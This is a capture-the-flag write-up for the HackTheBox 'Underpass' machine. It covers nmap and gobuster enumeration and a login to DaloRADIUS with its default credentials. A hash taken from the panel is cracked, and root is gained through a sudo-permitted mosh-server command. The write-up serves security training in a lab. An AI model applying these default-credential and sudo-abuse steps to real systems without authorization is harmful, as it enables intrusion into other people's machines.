---
title: "Underpass HackTheBox Writeup: DaloRADIUS Credentials and Sudo Mosh"
description: >-
  Underpass HackTheBox Easy Linux machine writeup covering UDP Enumeration,
  Default Credentials (DaloRADIUS), Password Cracking, Privilege Escalation via
  SUDO (mosh-server), with practical enumeration,
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - underpass
  - udp-enumeration
  - default-credentials-daloradius
  - password-cracking
  - privilege-escalation-via-sudo-mosh-server
  - penetration-testing
  - privilege-escalation
---

# Underpass

{% embed url="https://app.hackthebox.com/machines/641" %}

{% hint style="warning" %}
**Skills:**

* UDP Enumeration
* Default Credentials (DaloRADIUS)
* Password Cracking
* Privilege Escalation via SUDO (mosh-server)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2690).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2691).png" alt="" width="563"><figcaption></figcaption></figure>

### TCP

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.48 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2692).png" alt=""><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.48 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2693).png" alt=""><figcaption></figcaption></figure>

### UDP

**Scan of the most used UDP ports:**

We perform a scan of the 100 most common UDP ports:

```bash
nmap -sU --top-ports 100 --open -vvv -n 10.10.11.48 -oG allPortsUDP
```

<figure><img src="../../../.gitbook/assets/image (860).png" alt=""><figcaption></figcaption></figure>

* Ports identified: **161, 1812, 1813**.

<figure><img src="../../../.gitbook/assets/image (862).png" alt=""><figcaption></figcaption></figure>

**UDP Service Version Scan :**/ We target the identified ports for additional information:

```bash
nmap -sUCV -p161,1812,1813 10.10.11.48 -oN targetedUDP
```

<figure><img src="../../../.gitbook/assets/image (864).png" alt=""><figcaption></figcaption></figure>

**Observation initiale :**

* The domain **underpass.htb** is discovered.
* A CMS named **DaloRADIUS** is identified.

## CMS - **DaloRADIUS**

<figure><img src="../../../.gitbook/assets/image (847).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan directories with Gobuster:**/ We explore the website directories:

```bash
gobuster dir -u http://underpass.htb/daloradius/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Result: a directory named **`/app`** is discovered.

<figure><img src="../../../.gitbook/assets/image (848).png" alt=""><figcaption></figcaption></figure>

**Listing of subdirectories:**<br>

By exploring **`/app`**, we find:

```bash
gobuster dir -u http://underpass.htb/daloradius/app/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (849).png" alt=""><figcaption></figcaption></figure>

* A **login page for users**.

<figure><img src="../../../.gitbook/assets/image (850).png" alt=""><figcaption></figcaption></figure>

* A **login page for operators**.

<figure><img src="../../../.gitbook/assets/image (851).png" alt=""><figcaption></figcaption></figure>

**Access with DaloRADIUS default credentials:**/ By testing the default credentials for RADIUS:

* **Username:** `administrator`
* **Password:** `radius`/ These credentials work on the operator panel.

<figure><img src="../../../.gitbook/assets/image (852).png" alt=""><figcaption></figcaption></figure>

### **Sensitive Information Extraction:**

In the **Management** section we find a **username** and a **password hash**:

* **User:** `svcMosh`
* **Hash :** `412DD4759978ACFCC81DEAB01B382403`

<figure><img src="../../../.gitbook/assets/image (853).png" alt=""><figcaption></figcaption></figure>

### **Hash Cracking:**<br>

We use **CrackStation** to decrypt the hash:

{% embed url="https://crackstation.net/" %}

**Decrypted password:** `underwaterfriends`

<figure><img src="../../../.gitbook/assets/image (854).png" alt=""><figcaption></figcaption></figure>

**SSH connection:**/ With these credentials, we access the machine via SSH:

```bash
ssh svcMosh@underpass.htb

underwaterfriends
```

<figure><img src="../../../.gitbook/assets/image (855).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### SUDO - Mosh-Server

By checking permissions with the `sudo -l` command, we discover that user **svcMosh** can run the **mosh-server** binary with administrator privileges without providing a password

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/image (856).png" alt=""><figcaption></figcaption></figure>

> Since you have the option to run **mosh-server** as root, you can leverage this to establish a connection with **mosh** using **sudo** to run the server as administrator.

The following command will run **mosh-server** with root privileges, then establish a connection with the **mosh** client:

```bash
mosh --server="sudo /usr/bin/mosh-server" localhost
```

This will allow **mosh** to connect to the server **mosh-server** which is running as root on **localhost**. Using this method you will have privileged access to the machine with administrator rights.

<figure><img src="../../../.gitbook/assets/image (857).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (859).png" alt="" width="547"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (858).png" alt="" width="522"><figcaption></figcaption></figure>
